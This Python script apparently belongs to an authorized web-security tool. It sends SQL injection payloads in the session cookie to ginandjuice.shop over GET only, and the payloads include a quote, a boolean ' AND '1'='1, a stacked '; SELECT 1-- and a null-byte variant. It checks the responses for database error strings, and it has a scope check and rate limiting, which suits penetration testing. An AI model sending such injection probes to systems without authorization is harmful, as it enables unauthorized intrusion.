"""Read-only: does a quote in the session cookie reach SQL anywhere on a GET?

Round 9 recorded a tentative Burp claim of SQL injection through the session
cookie on /catalog/product/stock (a POST endpoint, NULL-byte WAF bypass). No
POST is sent here. This asks the weaker, safe question first: does a crafted
cookie change a plain GET? If the session is validated before any query, all
arms answer identically and the read-only route is inconclusive, which is the
honest result — not a negative one.
"""
from __future__ import annotations

import json
import sys
import time
import urllib.error
import urllib.request
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT))
from app import scope as scope_mod  # noqa: E402

BASE = "https://ginandjuice.shop"
OUT = Path("labs/real-world/gj-r17")
UA = "Udjat/1.2 (authorized read-only verifier; GET only)"
ARMS = {
    "no_cookie": None,
    "plain": "session=udjatprobe",
    "quote": "session=udjatprobe'",
    "boolean": "session=udjatprobe' AND '1'='1",
    "stacked": "session=udjatprobe'; SELECT 1--",
    "nullbyte": "session=udjatprobe%00'",
}
PATHS = ("/catalog", "/catalog/product?productId=1", "/order/details?orderId=0254809")


def get(path: str, cookie: str | None) -> tuple[int, str]:
    url = BASE + path
    if not scope_mod.is_in_scope(url, ["ginandjuice.shop"]):
        raise SystemExit("out of scope")
    headers = {"User-Agent": UA}
    if cookie:
        headers["Cookie"] = cookie
    req = urllib.request.Request(url, method="GET", headers=headers)
    try:
        with urllib.request.urlopen(req, timeout=25) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace")


report = {}
for path in PATHS:
    rows = {}
    for label, cookie in ARMS.items():
        status, body = get(path, cookie)
        rows[label] = {"status": status, "len": len(body),
                       "sql_error": any(s in body.lower() for s in (
                           "sql syntax", "sqlite", "mysql", "postgres",
                           "ora-", "unclosed quotation"))}
        print(f"{path:38s} {label:10s} {status} {len(body):6d} "
              f"sql_error={rows[label]['sql_error']}")
        time.sleep(0.6)
    report[path] = rows

(OUT / "cookie-sqli.json").write_text(json.dumps(report, indent=2), encoding="utf-8")
